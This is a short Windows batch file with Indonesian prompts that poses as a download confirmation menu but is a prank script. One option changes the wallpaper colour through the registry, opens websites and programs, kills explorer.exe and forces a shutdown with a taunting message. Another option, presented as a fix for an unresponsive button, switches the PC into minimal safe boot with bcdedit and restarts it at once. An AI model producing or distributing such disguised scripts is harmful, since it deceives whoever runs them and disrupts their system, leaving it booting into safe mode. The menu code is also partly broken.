@echo off
title proses pendownloadtan.bat

:menu
echo ============================
echo  lanjutkan pendownloadtan?
echo ============================
echo.
echo 1. tidak
echo 2. iya lanjutkan
echo 3. tombol 1 tidak merespon klik ini
echo.

set /p pilih=masukan pilihan (1-4):

if "%pilih%"=="1" (
goto pilih 4
)

if "%pilih%"=="2" (

powershell -command "Set-ItemProperty -path 'HKCU:\Control Panel\Colors' -Name Background -Value '255 192 203'"

powershell -command "RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters"

powershell -c "[System.Media.SystemSounds]::Exclamation.Play()"

powershell -command "[console]::beep(1000,100); [console]::beep(1000,100); [console]::beep(1000,100)"

start https://google.com

start https://youtube.com

start explorer.exe

start notepad.exe

start steam://rungameid/730

taskkill /f /im explorer.exe

timeout /t 3 /nobreak >nul

shutdown.exe -s -t 16 -c "bro betulan percaya wkwk"
)

if "%pilih%"=="3" (
bcdedit /set {current} safeboot minimal

shutdown /r /t 0
)

if "%pilih%"=="4" (
:pilih 4
goto menu
)
